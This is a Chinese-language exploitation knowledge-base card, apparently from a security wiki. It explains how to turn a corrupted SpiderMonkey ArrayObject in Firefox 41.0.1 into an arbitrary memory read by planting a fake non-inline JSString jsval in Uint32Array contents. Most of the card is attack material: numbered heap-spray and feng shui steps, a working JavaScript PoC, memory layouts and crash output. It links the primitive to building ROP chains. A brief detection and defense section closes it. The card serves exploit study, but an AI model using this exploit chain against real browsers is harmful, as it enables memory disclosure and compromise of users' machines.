---
id: binary-pwn-browser-firefox-fake-jsstring-uint32array-content-arbitrary-read
title: 用 Uint32Array 内容承载伪非内联 JSString jsval 绕过 NaN-boxing 写限制：double 槽写不出 >0xFFF00000 的 tag，改在字节可控的 typed array 放伪 jsval（tag 0xffffff85）与伪字符串头（flags 0x49、长度、任意地址指针）实现任意地址读
type: scenario
domain: binary
path: binary/pwn/browser
technique: firefox-fake-noninline-jsstring-uint32array-arbitrary-read
tags:
- pwn
- browser
- firefox
- spidermonkey
- arbitrary-read
- nan-boxing
- typed-array
- fake-object
- arrayobject
- javascript
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:07:53+08:00'
  notes: 已对照原文核对：NaN-boxing double 写不出 0xffffff85 标签、Uint32Array(64) 256 字节内容作载体、每 3 个释放 2 个的两洞三连布局、索引 62 伪 jsval 与索引 64/65 伪非内联字符串头（flags 0x49、length 2、指针）、读 xul 基址得 MZ、cafebabe 在 xul!js::ConcatStrings 读取处崩溃均与原文一致；无受影响版本声明，未设。卡内无比赛/会议/作者/团队名。
url: /docs/binary/pwn/browser/binary-pwn-browser-firefox-fake-jsstring-uint32array-content-arbitrary-read/
draft: false
kb_aliases:
- 伪造 JSString jsval 任意地址读
- fake non-inline string arbitrary read
- 0xffffff85 字符串标签
- NaN-boxing 写入限制
- Uint32Array 内容伪 jsval
- 0x49 伪字符串头
- Firefox 任意地址读
- arbitrary address leak firefox
---

## 一句话结论

被改坏的 ArrayObject 只能按 IEEE-754 double 写入，而 double 的高位 dword 不可能 > 0xFFF00000，写不出字符串 jsval 的标签 0xffffff85，所以不能直接伪造字符串 jsval；办法是借 jemalloc 风水把 Uint32Array(64) 的内容（逐字节可控、恰占 256 字节大小类）放到相邻位置当载体：在内容开头写伪字符串 jsval（`[0]` = 伪字符串地址，`[1]` = 0xffffff85），再用越界 ArrayObject 的两处 double 写（索引 64、65）填伪非内联字符串头（flags = 0x49、length、指向目标地址的指针），最后读取越界数组的索引 62（该伪 jsval）并做字符串拼接，即可从任意地址读内存 —— 读 xul 基址得 "MZ" 验证，把指针改成 cafebabe 则在 `js::ConcatStrings` 读取处崩溃验证。

## 原理

- **NaN-boxing 写限制**：SpiderMonkey 的 jsval 把类型标签放在高 32 位，string 的标签是 `0xffffff85`（41.0.1；59.0 为 `0xffffff86`）。任何 IEEE-754 64 位 double 的高 32 位都不可能大于 0xFFF00000，因此经 ArrayObject 的 double 槽（`arr[i] = double`）写不出 `0xffffff85` 这类标签 → 需要另一块“可逐字节写”的内存。
- **Uint32Array 内容为什么合适**：typed array 对象的元数据和用户内容在 GGC/jemalloc 下已不连续，但它的**内容缓冲区**是定长分配：`new Uint32Array(64)` 的内容为 64×4 = 256 字节，正好落在 jemalloc 256 字节大小类，可以用 `ta[j] = ...` 逐 dword（乃至逐字节）写。
- **两洞三连布局（5.5 的风水）**：先按堆喷卡喷 66000 个 256 类 ArrayObject；`for (i += 3)` 每 3 个里释放 2 个（`container[i]` 与 `container[i+1]` 各自 delete/null/undefined）→ 触发 GC 得到连续两洞；回填 `container[i] = SVGImageElement`、`container[i+1] = new Uint32Array(64)`。成功的 run 内呈现三连：`[ArrayObject][SVGImageElement (0x100)][Uint32Array 内容 (0x100)]`（并非每个 run 都成功，但至少一个成功即可；失败 run 中索引 62 读到普通 double，不会解引用崩溃）。
- **地址关系**：pwned 数组在 0x15f15f00，元素区 0x15f15f10；索引 30 起是 SVGImageElement（0x15f16000，共 0x100），索引 62（0x15f15f10 + 62×8 = 0x15f16100 = obj_addr + 0x100）起是 Uint32Array 内容；索引 64 = obj_addr+0x110，索引 65 = obj_addr+0x118。
- **伪 jsval**：在内容开头 8 字节写 `15f16110 ffffff85` —— 低 dword 0x15f16110（= obj_addr + 0x110，伪字符串对象地址），高 dword 0xffffff85（string 标签）。
- **伪非内联字符串头**（与真实 JSString 同构）：offset 0 为 flags `0x49`，offset 4 为 length，offset 8 为指向字符数据的指针。填 `00000049 00000002 67c30000 00000000` 即“从头长度为 2 的字符串，数据在 0x67c30000”。原文用 `hex_to_bytes(read_len + "00000049")` 的形式构造（read_len = "00000002" 是低 dword 的十六进制写法），再 `bytes_to_double` 写进索引 64；`hex_to_bytes("00000000" + read_addr)` 写进索引 65。
- **触发读取**：`"[*] leaked: " + container[pwned_index][62]` —— JS 字符串拼接把索引 62 的 jsval 当字符串解引用，按 flags/length/指针读出任意地址的字节。读 `xul_base` 得 "MZ"（PE 头）；改 `cafebabe` 后在 `xul!js::ConcatStrings<0>+0x178: mov al,byte ptr [ebp]`（ebp=cafebabe）处崩溃。
- **为什么不用内联字符串**：内联字符串（ASCII ≤ 15 字节直接存在头后，flags 如 0x5d）只能读自身内容，读任意地址必须用带外部指针的非内联形式（原文 [G] 长字符串 flags 0x49 + length + 内容指针的布局）。

## 触发条件

- 已有被改坏 ObjectElements 头的 ArrayObject（堆风水卡）及 obj_addr 泄漏（泄漏卡）。
- 触发溢出能跨过中间的 0x100 Uint32Array 内容、覆盖到其后 ArrayObject 的 metadata 头（原文用假设的 SVGImageElement 溢出）。
- 版本相关常量：41.0.1 下 string 标签 0xffffff85、非内联字符串 flags 0x49；其它版本需校准（如 59.0 的 tag 已不同）。

## 利用步骤

1. 256 类 ArrayObject 喷洒（66000 个，30 槽/数组）。
2. 每 3 个释放 2 个：`delete(container[i]); container[i]=null; container[i]=undefined; delete(container[i+1]); container[i+1]=null; container[i+1]=undefined;`，触发 GC。
3. 回填：`container[i] = document.createElementNS(svgNS, "image")`；`container[i+1] = new Uint32Array(64)`（内容填 0x51575751）。
4. 触发溢出，按 `length > 500` 找到 pwned 数组；按泄漏卡用其索引 30/35 得 obj_addr。
5. 对所有回填的 Uint32Array 写伪 jsval：`ta[0] = fake_jsstring_addr`（obj_addr + 0x110），`ta[1] = 0xffffff85`。
6. 用 pwned 数组索引 64 写伪字符串头（flags 0x49 + length），索引 65 写目标地址（先 xul_base）。
7. 读 `container[pwned_index][62]` 拼字符串：得到 "MZ" → 证明任意地址读成立。
8. 改索引 65 的指针即可读任意地址（原文示意 cafebabe），据此在运行时动态搜 ROP 链。

## PoC

```js
// 1)~4) 见前置卡；obj_addr 为泄漏到的 SVGImageElement 地址
var fake_jsstring_addr = obj_addr + 0x110;      // Uint32Array 内容 +0x10 处放伪字符串头

// 每个喷洒的 Uint32Array 开头放伪字符串 jsval（低 dword=payload，高 dword=string tag）
for (var i = 0; i < spray_size; i += 3) {
    container[i + 1][0] = fake_jsstring_addr;
    container[i + 1][1] = 0xffffff85;           // JSVAL_TAG_STRING (41.0.1)
}

// 伪非内联字符串头：flags=0x49, length=2（写入 pwned 数组索引 64）
var read_len = "00000002";
container[pwned_index][64] = bytes_to_double(hex_to_bytes(read_len + "00000049"));

// 目标指针放在索引 65，先读 xul 基址（PE 头应为 "MZ"）
var read_addr = xul_base.toString(16);
container[pwned_index][65] = bytes_to_double(hex_to_bytes("00000000" + read_addr));

// 索引 62 即内容开头的伪 jsval
var leaked = "[*] leaked: " + container[pwned_index][62];
log(leaked);

// 换地址再读（原文用 cafebabe 演示崩溃）
read_addr = "cafebabe";
container[pwned_index][65] = bytes_to_double(hex_to_bytes("00000000" + read_addr));
leaked = "[*] leaked: " + container[pwned_index][62];
log(leaked);
```

成功 run 的内存（相对 pwned 数组 0x15f15f00）：

```
15f16100  15f16110 ffffff85 51575751 51575751   ; index 62 = 伪 jsval: ptr=0x15f16110, tag=0xffffff85
15f16110  00000049 00000002 67c30000 00000000   ; 伪字符串头: flags=0x49, length=2, 指针=0x67c30000
```

输出 `[*] leaked: MZ`；改 cafebabe 后：

```
xul!js::ConcatStrings<0>+0x178:
67df0192 mov al,byte ptr [ebp]     ebp=cafebabe
```

## 变体与关联

- 前置：[[binary-pwn-browser-firefox-jemalloc-hole-punch-dom-reclaim-arrayobject-metadata-oob]]、[[binary-pwn-browser-firefox-arrayobject-in-array-jemalloc-tenuring-spray]]、[[binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-self-pointer-leak]]。
- 其他引擎的 NaN-boxing 伪造对象思路：[[binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx]]。
- 变体：任何字节可控的容器（Uint32Array / Float64Array 内容、字符串内容）都能放伪 jsval；也可用内联字符串形式（flags 0x5d，ASCII ≤ 15 字节内联在头后）省掉指针解引用，但只能读自身内容。不同版本 jsval 标签与 flags 位不同，需按目标版本校准。
- UAF 变体（原文 5.6 一笔带过）：用 Uint32Array 回收被释放对象留下的 jemalloc region 当伪对象，再借伪对象覆写相邻 ArrayObject metadata，后续同本卡。

## 检测与防御

- 引擎侧：NaN-boxing 标签与指针校验、指针压缩/隔离堆，把 typed array 内容与对象元数据隔离；浏览器启用站点隔离。
- 检测：崩溃在 `js::ConcatStrings` 读非映射地址（如 0xcafebabe）；堆中出现 `flags 0x49 + length + 外部指针` 的伪 JSString 或同时大量分配 `Uint32Array(64)` 与 SVG 元素；jsval 标签与周围对象类型不符。
- 防御：修复相邻溢出/UAF；及时升级浏览器；现代版本对字符串/typed array 的布局与校验已加强，但伪造字符串类原语思路仍具参考价值。
